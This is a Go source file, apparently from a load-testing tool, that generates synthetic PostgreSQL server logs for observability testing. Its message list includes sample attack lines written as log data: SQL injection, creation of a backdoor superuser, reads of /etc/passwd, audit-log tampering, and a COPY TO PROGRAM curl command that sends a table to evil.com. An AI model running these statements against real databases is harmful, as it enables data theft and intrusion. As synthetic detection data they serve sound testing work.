package postgres

import (
	"context"
	"fmt"
	"math/rand"
	"strings"
	"sync"
	"time"

	"github.com/observiq/blitz/embed"
	"github.com/observiq/blitz/generator"
	"github.com/observiq/blitz/generator/count"
	"github.com/observiq/blitz/generator/resource"
	"github.com/observiq/blitz/internal/condition"
	"github.com/observiq/blitz/internal/generator/pacing"
	"github.com/observiq/blitz/internal/traffic"
	"github.com/observiq/blitz/telemetry"
	"go.opentelemetry.io/otel/attribute"
	"go.opentelemetry.io/otel/metric"
	"go.uber.org/zap"
)

const (
	componentName = "postgres"

	// error types
	errorTypeUnknown = "unknown"
	errorTypeTimeout = "timeout"

	// severity levels
	severityLog     = "LOG"
	severityError   = "ERROR"
	severityFatal   = "FATAL"
	severityPanic   = "PANIC"
	severityWarning = "WARNING"
	severityNotice  = "NOTICE"
	severityDebug   = "DEBUG"
	severityInfo    = "INFO"
)

// postgresLogData represents the data needed to generate a PostgreSQL log entry
type postgresLogData struct {
	timestamp   time.Time
	processID   int
	user        string
	database    string
	app         string
	clientAddr  string
	sessionID   string
	virtualTxID string
	txID        int64
	lineNum     int
	severity    string
	message     string
}

// Generator generates PostgreSQL log format log data
type Generator struct {
	embed.ProducerMarker

	logger   *zap.Logger
	load     *pacing.Load
	consumer embed.LogConsumer
	static   *resource.StaticResources
	sessions *traffic.Sessions // nil to make every one up
	launched time.Time         // when the host booted, unless its hook says otherwise
	wg       sync.WaitGroup
	stopCh   chan struct{}
	tracker  *count.Tracker
	metrics  *generator.Metrics
}

type logMessage struct {
	severity string
	message  string
	// inSession says that a session can write it and then go on. With traffic, a line
	// belongs to a session of the environment, so there are no others.
	inSession bool
}

// Whether a message is one of a session that goes on. These come from elsewhere: logins,
// good or bad, whatever names another session or process, and what the server's own
// processes write.
const (
	inSession = true
	elsewhere = false
)

// Predefined lists for fast random generation
var (
	users = []string{
		"postgres",
		"admin",
		"app_user",
		"readonly_user",
		"write_user",
		"analytics_user",
		"backup_user",
		"monitoring_user",
	}

	databases = []string{
		"postgres",
		"mydb",
		"appdb",
		"analytics",
		"warehouse",
		"testdb",
		"production",
		"staging",
	}

	applications = []string{
		"psql",
		"pgAdmin",
		"pg_dump",
		"pg_restore",
		"application",
		"webapp",
		"api_server",
		"worker",
		"cron",
		"backup_script",
		"-", // empty application name
	}

	logMessages = []logMessage{
		// Normal operations
		{severityLog, "statement: SELECT * FROM users WHERE id = $1", inSession},
		{severityLog, "statement: INSERT INTO orders (user_id, total) VALUES ($1, $2)", inSession},
		{severityLog, "statement: UPDATE products SET stock = stock - $1 WHERE id = $2", inSession},
		{severityLog, "statement: DELETE FROM sessions WHERE expires_at < NOW()", inSession},
		{severityLog, "statement: BEGIN", inSession},
		{severityLog, "statement: COMMIT", inSession},
		{severityLog, "statement: ROLLBACK", inSession},
		{severityLog, "statement: SELECT COUNT(*) FROM transactions WHERE created_at > $1", inSession},
		{severityLog, "statement: CREATE INDEX idx_user_email ON users(email)", inSession},
		{severityLog, "statement: ANALYZE users", inSession},
		{severityLog, "statement: VACUUM ANALYZE orders", inSession},
		{severityLog, "duration: 12.345 ms", inSession},
		{severityLog, "duration: 45.678 ms", inSession},
		{severityLog, "duration: 123.456 ms", inSession},
		{severityLog, "duration: 1.234 ms", inSession},
		{severityLog, "connection received: host=127.0.0.1 port=54321", elsewhere},
		{severityLog, "connection authorized: user=postgres database=postgres", elsewhere},
		{severityLog, madeUpEnd, elsewhere},
		{severityLog, "checkpoint starting: time", elsewhere},
		{severityLog, "checkpoint complete: wrote 1024 buffers (6.3%); 0 WAL file(s) added, 0 removed, 1 recycled; write=12.345 s, sync=0.123 s, total=12.468 s; sync files=10, longest=0.045 s, average=0.012 s; distance=16384 kB, estimate=24576 kB", elsewhere},
		{severityNotice, "relation \"public.users\" already exists, skipping", inSession},
		{severityWarning, "there is no transaction in progress", inSession},
		{severityWarning, "column \"email\" does not exist", inSession},
		{severityError, "syntax error at or near \"SELECT\"", inSession},
		{severityError, "relation \"nonexistent\" does not exist", inSession},
		{severityError, "duplicate key value violates unique constraint \"users_pkey\"", inSession},
		{severityError, "column \"invalid_col\" does not exist", inSession},
		{severityError, "permission denied for table \"users\"", inSession},
		{severityError, "connection to server at \"192.168.1.100\", port 5432 failed: Connection refused", elsewhere},
		{severityInfo, "database system was shut down at 2024-01-15 10:23:45 UTC", elsewhere},
		{severityInfo, "database system is ready to accept connections", elsewhere},
		{severityInfo, "autovacuum launcher started", elsewhere},
		{severityInfo, "autovacuum launcher shutting down", elsewhere},
		{severityDebug, "checkpoint record is at 0/12345678", elsewhere},
		{severityDebug, "redo record is at 0/12345678; undo record is at 0/0; shutdown TRUE", elsewhere},

		// Security: Authentication failures (brute force patterns)
		{severityFatal, "password authentication failed for user \"admin\"", elsewhere},
		{severityFatal, "password authentication failed for user \"root\"", elsewhere},
		{severityFatal, "password authentication failed for user \"postgres\"", elsewhere},
		{severityFatal, "password authentication failed for user \"sa\"", elsewhere},
		{severityFatal, "no pg_hba.conf entry for host \"10.0.0.50\", user \"admin\", database \"production\"", elsewhere},
		{severityFatal, "too many connections for role \"app_user\"", elsewhere},
		{severityWarning, "connection rejected: too many connections for database \"production\"", elsewhere},
		{severityError, "authentication failed for user \"backup_admin\": invalid credentials", elsewhere},

		// Security: SQL injection attempts
		{severityError, "syntax error at or near \"'\" at character 42", inSession},
		{severityLog, "statement: SELECT * FROM users WHERE username = '' OR '1'='1'", inSession},
		{severityLog, "statement: SELECT * FROM users WHERE id = 1; DROP TABLE users;--", inSession},
		{severityLog, "statement: SELECT * FROM accounts WHERE id = 1 UNION SELECT password FROM credentials", inSession},
		{severityLog, "statement: SELECT * FROM products WHERE name = ''; WAITFOR DELAY '00:00:10'--", inSession},
		{severityLog, "statement: SELECT password FROM users WHERE username = 'admin'--", inSession},
		{severityLog, "statement: INSERT INTO users VALUES (1, 'hacker', (SELECT password FROM users WHERE username='admin'))", inSession},
		{severityWarning, "statement execution time exceeded threshold: 30000 ms", inSession},

		// Security: Privilege escalation attempts
		{severityError, "permission denied to create role", inSession},
		{severityError, "must be superuser to alter superuser roles or change superuser attribute", inSession},
		{severityLog, "statement: ALTER ROLE app_user WITH SUPERUSER", inSession},
		{severityLog, "statement: ALTER ROLE readonly_user WITH CREATEROLE CREATEDB", inSession},
		{severityLog, "statement: GRANT ALL PRIVILEGES ON ALL TABLES IN SCHEMA public TO attacker", inSession},
		{severityLog, "statement: CREATE ROLE backdoor_admin WITH SUPERUSER LOGIN PASSWORD 'hacked123'", inSession},
		{severityError, "permission denied for schema pg_catalog", inSession},
		{severityFatal, "role \"app_user\" is not permitted to log in", elsewhere},

		// Security: Data exfiltration patterns
		{severityLog, "statement: COPY (SELECT * FROM customers) TO '/tmp/customers_dump.csv'", inSession},
		{severityLog, "statement: COPY users TO PROGRAM 'curl -X POST -d @- http://evil.com/exfil'", inSession},
		{severityLog, "statement: SELECT * FROM credit_cards", inSession},
		{severityLog, "statement: SELECT ssn, dob, full_name FROM pii_data", inSession},
		{severityLog, "statement: pg_dump --table=passwords --data-only production", inSession},
		{severityWarning, "large data transfer detected: 50000 rows returned", inSession},
		{severityLog, "statement: SELECT pg_read_file('/etc/passwd')", inSession},
		{severityLog, "statement: SELECT lo_export(12345, '/tmp/secret.txt')", inSession},

		// Security: Suspicious administrative actions
		{severityLog, "statement: DROP DATABASE production", inSession},
		{severityLog, "statement: TRUNCATE TABLE audit_logs", inSession},
		{severityLog, "statement: DELETE FROM security_events WHERE created_at < NOW()", inSession},
		{severityLog, "statement: ALTER TABLE audit_logs DISABLE TRIGGER ALL", inSession},
		{severityWarning, "parameter \"log_statement\" changed to \"none\"", elsewhere},
		{severityWarning, "parameter \"log_connections\" changed to \"off\"", elsewhere},
		{severityLog, "statement: UPDATE pg_authid SET rolpassword = 'md5' || md5('newpass' || 'postgres')", inSession},

		// Security: Anomalous access patterns
		{severityWarning, "connection from unusual IP range: 185.220.101.0/24 (known Tor exit node)", elsewhere},
		{severityWarning, "off-hours database access detected from user \"admin\" at 03:24:15 UTC", elsewhere},
		{severityLog, "connection received: host=192.168.1.100 port=54321 (outside normal subnet)", elsewhere},
		{severityError, "SSL connection required but client connected without SSL", elsewhere},
		{severityWarning, "multiple databases accessed in single session: production, staging, backup", elsewhere},

		// Long-form operational messages (~200 chars each)
		{severityLog, "statement: SELECT u.id, u.username, u.email, u.first_name, u.last_name, u.created_at, u.updated_at, u.status, u.role FROM users u INNER JOIN user_profiles up ON u.id = up.user_id WHERE u.active = true AND u.last_login > NOW() - INTERVAL '30 days' ORDER BY u.created_at DESC LIMIT 100", inSession},
		{severityLog, "duration: 1234.567 ms  plan: Query Text: SELECT * FROM orders WHERE customer_id = $1 AND status IN ($2, $3)  ->  Index Scan using idx_orders_customer on orders  (cost=0.43..45.67 rows=50 width=300) (actual time=0.084..1.234 rows=50 loops=1)", inSession},
		{severityLog, "automatic vacuum of table \"production.public.user_events\": index scans: 2, pages: 0 removed, 125834 remain, 0 frozen, tuples: 50234 removed, 2847531 remain, 23456 are dead but not yet removable, oldest xmin: 1234567890", elsewhere},
		{severityLog, "checkpoint complete: wrote 4096 buffers (25.0%); 2 WAL file(s) added, 1 removed, 3 recycled; write=45.678 s, sync=2.345 s, total=48.023 s; sync files=42, longest=0.890 s, average=0.055 s; distance=65536 kB, estimate=98304 kB, lsn=0/A1B2C3D4", elsewhere},
		{severityLog, "statement: INSERT INTO audit_log (user_id, action, resource_type, resource_id, ip_address, user_agent, metadata, created_at) VALUES ($1, $2, $3, $4, $5, $6, $7::jsonb, NOW()) RETURNING id, created_at", inSession},
		{severityError, "duplicate key value violates unique constraint \"users_email_key\" DETAIL: Key (email)=(john.doe@example.com) already exists. SCHEMA NAME: public TABLE NAME: users CONSTRAINT NAME: users_email_key", inSession},
		{severityLog, "statement: UPDATE order_items SET quantity = $1, unit_price = $2, total_price = $1 * $2, updated_at = NOW() WHERE order_id = $3 AND product_id = $4 AND status NOT IN ('shipped', 'delivered', 'cancelled')", inSession},
		{severityLog, "connection authorized: user=analytics_user database=warehouse SSL enabled (protocol=TLSv1.3, cipher=TLS_AES_256_GCM_SHA384, compression=off) application_name=reporting_service host=10.0.1.45 port=54321", elsewhere},
		{severityLog, "statement: SELECT p.id, p.name, p.price, p.stock_quantity, c.name AS category, b.name AS brand FROM products p JOIN categories c ON p.category_id = c.id JOIN brands b ON p.brand_id = b.id WHERE p.active = true AND p.stock_quantity > 0 AND p.price BETWEEN $1 AND $2 ORDER BY p.popularity_score DESC LIMIT $3 OFFSET $4", inSession},
		{severityWarning, "temporary file: path \"base/pgsql_tmp/pgsql_tmp12345.0\", size 104857600 bytes. Temporary file created for sort operation on relation users; consider increasing work_mem (currently 4MB) to reduce disk spills", elsewhere},
		{severityLog, "statement: WITH ranked_orders AS (SELECT o.*, ROW_NUMBER() OVER (PARTITION BY o.customer_id ORDER BY o.created_at DESC) AS rn FROM orders o WHERE o.status = 'completed') SELECT * FROM ranked_orders WHERE rn <= 5 AND customer_id = $1", inSession},
		{severityLog, "replication: started streaming WAL from primary at 0/15000000 on timeline 1; replication slot pg_slot_01 confirmed flush up to 0/15001234, restart lsn 0/14FFFF00, output plugin pgoutput", elsewhere},
		{severityError, "deadlock detected DETAIL: Process 12345 waits for ShareLock on transaction 9876543; blocked by process 67890. Process 67890 waits for ShareLock on transaction 1234567; blocked by process 12345. HINT: See server log for query details.", elsewhere},
		{severityLog, "statement: SELECT t.id, t.amount, t.currency, t.status, t.created_at, a.balance, a.account_number FROM transactions t JOIN accounts a ON t.account_id = a.id WHERE t.created_at >= NOW() - INTERVAL '24 hours' AND t.status IN ('pending', 'processing') ORDER BY t.created_at ASC FOR UPDATE SKIP LOCKED LIMIT 100", inSession},
		{severityLog, "autovacuum: found 15234 removable, 8924521 nonremovable row versions in 42561 out of 189432 pages TABLE: production.public.events VACUUM: index scans: 3, pages: 8421 removed, 180011 remain, 0 skipped due to pins, 42 skipped frozen", elsewhere},
		{severityLog, "statement: COPY (SELECT id, user_id, event_type, event_data::text, created_at FROM events WHERE created_at BETWEEN $1 AND $2 ORDER BY created_at ASC) TO STDOUT WITH (FORMAT CSV, HEADER true, DELIMITER ',', QUOTE '\"', ESCAPE '\\')", inSession},
		{severityWarning, "slow query detected: duration=8932.456 ms statement=SELECT * FROM large_table JOIN another_table USING (id) WHERE condition = true GROUP BY category HAVING COUNT(*) > 100 ORDER BY total DESC; rows_returned=45231; rows_examined=10234567", inSession},
		{severityLog, "statement: CREATE INDEX CONCURRENTLY idx_events_user_created ON events (user_id, created_at DESC) INCLUDE (event_type, metadata) WHERE deleted_at IS NULL AND status = 'active'; progress: 45% complete, 234521 tuples scanned, 156234 indexed", inSession},
		{severityLog, "logical replication apply worker for subscription \"sub_reporting\" has started; remote relation public.transactions (id integer, amount numeric, status text, created_at timestamp) mapped to local relation public.transactions", elsewhere},
		{severityLog, "statement: SELECT schemaname, tablename, attname, n_distinct, correlation, most_common_vals[1:5], histogram_bounds[1:10] FROM pg_stats WHERE schemaname = 'public' AND tablename IN ('users', 'orders', 'transactions', 'events') ORDER BY schemaname, tablename, attname", inSession},
		{severityError, "relation \"pg_temp_12345.temp_analysis_results\" does not exist CONTEXT: SQL statement \"SELECT * FROM temp_analysis_results WHERE score > $1\" PL/pgSQL function compute_scores(integer) line 42 at SQL statement DETAIL: function called at 2024-01-15 03:24:55 UTC", inSession},
	}
)

// New creates a new PostgreSQL log generator. The consumer receives
// each generated record as a size-1 batch via ConsumeLogs.
func New(logger *zap.Logger, workers int, rate time.Duration, consumer embed.LogConsumer, tel embed.TelemetrySettings, opts ...generator.Option) (*Generator, error) {
	if logger == nil {
		return nil, fmt.Errorf("logger cannot be nil")
	}

	if workers < 1 {
		return nil, fmt.Errorf("workers must be 1 or greater, got %d", workers)
	}

	if consumer == nil {
		return nil, fmt.Errorf("consumer cannot be nil")
	}

	metrics, err := generator.NewMetrics(tel.MeterProvider)
	if err != nil {
		return nil, fmt.Errorf("build generator metrics: %w", err)
	}

	o := generator.NewOptions(opts...)
	return &Generator{
		logger:   logger,
		load:     pacing.NewLoad(workers, rate),
		consumer: consumer,
		static:   resource.FromIdentity(o.Identity, componentName).Under(o.Hook),
		sessions: o.Sessions,
		launched: o.Launched,
		metrics:  metrics,
		stopCh:   make(chan struct{}),
	}, nil
}

// Name returns the module identifier.
func (g *Generator) Name() string { return componentName }

// Start launches the worker goroutines that push generated records to
// the configured consumer.
func (g *Generator) Start(_ context.Context) error {
	workers, rate := g.load.Get()
	g.logger.Info("Starting PostgreSQL log generator",
		zap.Int("workers", workers),
		zap.Duration("rate", rate),
	)

	g.load.Start(func(id int) {
		g.wg.Add(1)
		go g.worker(id) // #nosec G118 -- workers are bounded by Stop() and the WaitGroup, not the Start context
	}, g.metrics.WorkersRecorder(componentName))

	return nil
}

// Stop stops the PostgreSQL log generator and waits for all workers to finish.
func (g *Generator) Stop(ctx context.Context) error {
	g.logger.Info("Stopping PostgreSQL log generator")
	g.load.Stop()
	g.metrics.BlitzGeneratorActiveWorkersGauge.Record(ctx, 0, componentName)

	close(g.stopCh)

	done := make(chan struct{})
	go func() {
		g.wg.Wait()
		close(done)
	}()

	select {
	case <-done:
		g.logger.Info("PostgreSQL log generator stopped")
		return nil
	case <-ctx.Done():
		return ctx.Err()
	}
}

// Load is how much the generator sends, which can change while it runs.
func (g *Generator) Load() *pacing.Load { return g.load }

// SetCountTracker sets the finite generation count tracker.
func (g *Generator) SetCountTracker(t *count.Tracker) {
	g.tracker = t
}

// worker is the main worker loop that generates and writes logs
func (g *Generator) worker(workerID int) {
	defer g.wg.Done()

	backoffConfig := g.load.Backoff(workerID, g.static.Hook())

	// Drive the timer from this goroutine only. backoff.ExponentialBackOff is
	// not safe for concurrent use, so we never hand it to backoff.NewTicker's
	// internal goroutine; instead we own every NextBackOff/Reset call here.
	timer := time.NewTimer(backoffConfig.NextBackOff())
	defer timer.Stop()

	for {
		select {
		case <-g.stopCh:
			g.logger.Debug("Worker stopping", zap.Int("worker_id", workerID))
			return
		case <-backoffConfig.Changed():
			if !backoffConfig.Adapt(g.stopCh, timer) {
				return
			}
		case <-timer.C:
			if backoffConfig.Hold(timer) {
				continue
			}
			permit, wait, ok := g.tracker.Acquire()
			if !ok {
				if !pacing.AwaitWake(g.stopCh, wait, backoffConfig, timer) {
					return
				}
				continue
			}
			err := g.generateAndWriteLog(count.WithPermit(context.Background(), permit), workerID)
			if err != nil {
				g.logger.Error("Failed to write log",
					zap.Int("worker_id", workerID),
					zap.Error(err))
				permit.Release()
				timer.Reset(backoffConfig.NextBackOff())
				continue
			}
			permit.Commit()
			backoffConfig.Reset()
			timer.Reset(backoffConfig.NextBackOff())
		}
	}
}

// generateAndWriteLog generates a random log and writes it
func (g *Generator) generateAndWriteLog(ctx context.Context, _ int) error {
	logData, err := g.generatePostgresLogData()
	if err != nil {
		g.recordWriteError(errorTypeUnknown, err)
		return fmt.Errorf("generate PostgreSQL log data: %w", err)
	}

	logRecord, err := formatAsPostgres(logData, g.static)
	if err != nil {
		g.recordWriteError(errorTypeUnknown, err)
		return fmt.Errorf("format log as PostgreSQL: %w", err)
	}

	g.metrics.BlitzGeneratorEntriesCounter.Add(context.Background(), 1, componentName)

	ctx, cancel := context.WithTimeout(ctx, 5*time.Second)
	defer cancel()

	if err := g.consumer.ConsumeLogs(ctx, []embed.LogRecord{logRecord}); err != nil {
		errorType := errorTypeUnknown
		if ctx.Err() == context.DeadlineExceeded {
			errorType = errorTypeTimeout
		}
		g.recordWriteError(errorType, err)
		return err
	}

	return nil
}

// generatePostgresLogData generates random PostgreSQL log data
func (g *Generator) generatePostgresLogData() (*postgresLogData, error) {
	r := rand.New(rand.NewSource(time.Now().UnixNano())) // #nosec G404

	data := &postgresLogData{
		timestamp:   time.Now(),
		processID:   r.Intn(99999) + 1000,                    // #nosec G404
		user:        users[r.Intn(len(users))],               // #nosec G404
		database:    databases[r.Intn(len(databases))],       // #nosec G404
		app:         applications[r.Intn(len(applications))], // #nosec G404
		clientAddr:  generateRandomIP(r),
		sessionID:   fmt.Sprintf("%08x", r.Uint32()),                    // #nosec G404
		virtualTxID: fmt.Sprintf("%d/%d", r.Intn(20)+1, r.Intn(1000)+1), // #nosec G404
		txID:        r.Int63n(9000000000) + 1000000000,                  // #nosec G404
		lineNum:     r.Intn(99999) + 1,                                  // #nosec G404
	}

	// Select a random log message
	logEntry := condition.Draw(g.static.Hook().Now(), r,
		func() logMessage {
			for {
				m := logMessages[r.Intn(len(logMessages))] // #nosec G404
				if g.sessions == nil || m.inSession {
					return m
				}
			}
		},
		func(m logMessage) bool { return m.severity == severityError || m.severity == severityFatal })
	data.severity = logEntry.severity
	data.message = logEntry.message

	if logEntry.message == madeUpEnd {
		now := g.static.Hook().Time()
		data.message = sessionEnd(min(madeUpSession, now.Sub(g.static.Hook().Booted(now, g.launched)))) // no longer than the server runs
	}

	if g.sessions != nil {
		s, ok := g.sessions.Next(r.Uint64()) // #nosec G404
		if ok {
			data.describe(s)
		} else {
			data.clientAddr = "[local]" // A program on its own machine: the server's name for its socket.
		}
	}
	return data, nil
}

// madeUpSession is how long a session takes that is not one of the environment, and
// madeUpEnd the message at its end.
const madeUpSession = 5*time.Minute + 23*time.Second + 123*time.Millisecond

var madeUpEnd = sessionEnd(madeUpSession)

// sessionEnd is what log_disconnections writes about a session.
func sessionEnd(lasted time.Duration) string {
	t := lasted.Milliseconds()
	return fmt.Sprintf("disconnection: session time: %d:%02d:%02d.%03d", t/3600000, t/60000%60, t/1000%60, t%1000)
}

// describe makes data a line of a session. All lines of a session have the same
// process, and name the same user, database and application once those are known.
func (d *postgresLogData) describe(s traffic.Session) {
	of := rand.New(rand.NewSource(int64(s.ID))) // #nosec G115 G404 -- any 64 bits
	d.processID = of.Intn(99999) + 1000
	d.user = users[of.Intn(len(users))]
	d.database = databases[of.Intn(len(databases))]
	d.app = applications[of.Intn(len(applications))]
	d.sessionID = fmt.Sprintf("%08x", of.Uint32())
	d.clientAddr = s.Client.IP.String()
	database := d.database // in messages, which leave it empty where the prefix says [unknown]
	if s.Replication {
		// It connects with the name of the system account that PostgreSQL runs as, the
		// default of primary_conninfo, and asks for no database.
		d.user, database, d.database, d.app = "postgres", "", "[unknown]", "walreceiver"
	}
	switch {
	case s.Opened:
		// Nobody has logged in yet, which the server says like this.
		d.user, d.database, d.app = "[unknown]", "[unknown]", "[unknown]"
		d.severity, d.message = severityLog, fmt.Sprintf("connection received: host=%s port=%d", d.clientAddr, s.Client.Port)
	case s.Authorized:
		d.severity, d.message = severityLog, fmt.Sprintf("replication connection authorized: user=%s application_name=%s", d.user, d.app)
		d.app = "[unknown]" // the setting takes effect only after this
	case s.Closed:
		d.severity, d.message = severityLog, fmt.Sprintf("%s user=%s database=%s host=%s port=%d", sessionEnd(s.Lasted()), d.user, database, d.clientAddr, s.Client.Port)
	}
}

// generateRandomIP generates a random IP address
func generateRandomIP(r *rand.Rand) string {
	return fmt.Sprintf("%d.%d.%d.%d",
		r.Intn(256), // #nosec G404
		r.Intn(256), // #nosec G404
		r.Intn(256), // #nosec G404
		r.Intn(256)) // #nosec G404
}

// formatAsPostgres converts postgresLogData to PostgreSQL log format
// Format: %t [%p]: user=%u,db=%d,app=%a,client=%h <severity>: <message>
// Example: 2024-01-15 10:23:45.123 UTC [12345]: user=postgres,db=mydb,app=psql,client=127.0.0.1 LOG:  statement: SELECT * FROM users;
func formatAsPostgres(data *postgresLogData, static *resource.StaticResources) (embed.LogRecord, error) {
	// Format timestamp as PostgreSQL does: YYYY-MM-DD HH:MM:SS.mmm UTC
	timestampStr := data.timestamp.UTC().Format("2006-01-02 15:04:05.000 MST")

	// Format the log line prefix: timestamp [process_id]: user=...,db=...,app=...,client=...,session=...,vxid=...,txid=...,line=...
	prefix := fmt.Sprintf("%s [%d]: user=%s,db=%s,app=%s,client=%s,session=%s,vxid=%s,txid=%d,line=%d",
		timestampStr,
		data.processID,
		data.user,
		data.database,
		data.app,
		data.clientAddr,
		data.sessionID,
		data.virtualTxID,
		data.txID,
		data.lineNum,
	)

	// Format the full log line: prefix <severity>: <message>
	postgresLine := fmt.Sprintf("%s %s:  %s",
		prefix,
		data.severity,
		data.message,
	)

	return embed.LogRecord{
		Message: postgresLine,
		ParseFunc: func(message string) (map[string]any, error) {
			parsed := make(map[string]any)

			// Parse timestamp [process_id]: user=...,db=...,app=...,client=... <severity>: <message>
			parts := strings.SplitN(message, "]: ", 2)
			if len(parts) < 2 {
				return parsed, nil
			}

			prefixPart := parts[0]
			rest := parts[1]

			// Extract timestamp and process ID from prefix
			timestampEnd := strings.Index(prefixPart, " [")
			if timestampEnd > 0 {
				parsed["timestamp"] = prefixPart[:timestampEnd]
			}
			processStart := strings.Index(prefixPart, "[")
			processEnd := strings.Index(prefixPart, "]")
			if processStart >= 0 && processEnd > processStart {
				parsed["process_id"] = prefixPart[processStart+1 : processEnd]
			}

			// Parse user=...,db=...,app=...,client=...,session=...,vxid=...,txid=...,line=... from prefix
			prefixFields := strings.SplitSeq(prefixPart, ",")
			for field := range prefixFields {
				if strings.Contains(field, "user=") {
					parsed["user"] = strings.TrimPrefix(field[strings.Index(field, "user="):], "user=")
				}
				if strings.Contains(field, "db=") {
					parsed["database"] = strings.TrimPrefix(field[strings.Index(field, "db="):], "db=")
				}
				if strings.Contains(field, "app=") {
					parsed["app"] = strings.TrimPrefix(field[strings.Index(field, "app="):], "app=")
				}
				if strings.Contains(field, "client=") {
					parsed["client"] = strings.TrimPrefix(field[strings.Index(field, "client="):], "client=")
				}
				if strings.Contains(field, "session=") {
					parsed["session"] = strings.TrimPrefix(field[strings.Index(field, "session="):], "session=")
				}
				if strings.Contains(field, "vxid=") {
					parsed["vxid"] = strings.TrimPrefix(field[strings.Index(field, "vxid="):], "vxid=")
				}
				if strings.Contains(field, "txid=") {
					parsed["txid"] = strings.TrimPrefix(field[strings.Index(field, "txid="):], "txid=")
				}
				if strings.Contains(field, "line=") {
					parsed["line"] = strings.TrimPrefix(field[strings.Index(field, "line="):], "line=")
				}
			}

			// Parse severity and message from rest
			severityParts := strings.SplitN(rest, ": ", 2)
			if len(severityParts) >= 1 {
				parsed["severity"] = strings.TrimSpace(severityParts[0])
			}
			if len(severityParts) >= 2 {
				parsed["message"] = severityParts[1]
			}

			return parsed, nil
		},
		Metadata: embed.LogRecordMetadata{
			Timestamp: data.timestamp,
			Severity:  data.severity,
			Resource:  static.Record(),
		},
	}, nil
}

// recordWriteError records a write error metric
func (g *Generator) recordWriteError(errorType string, err error) {
	g.metrics.BlitzGeneratorWriteErrorsCounter.Add(context.Background(), 1, componentName,
		metric.WithAttributeSet(attribute.NewSet(attribute.String("error_type", errorType))),
	)
	g.logger.Debug("Recorded write error",
		zap.String("error_type", errorType),
		zap.Error(err),
	)
}

// SupportedTelemetry returns the telemetry types this generator produces.
func (g *Generator) SupportedTelemetry() []telemetry.Type {
	return []telemetry.Type{telemetry.Logs}
}
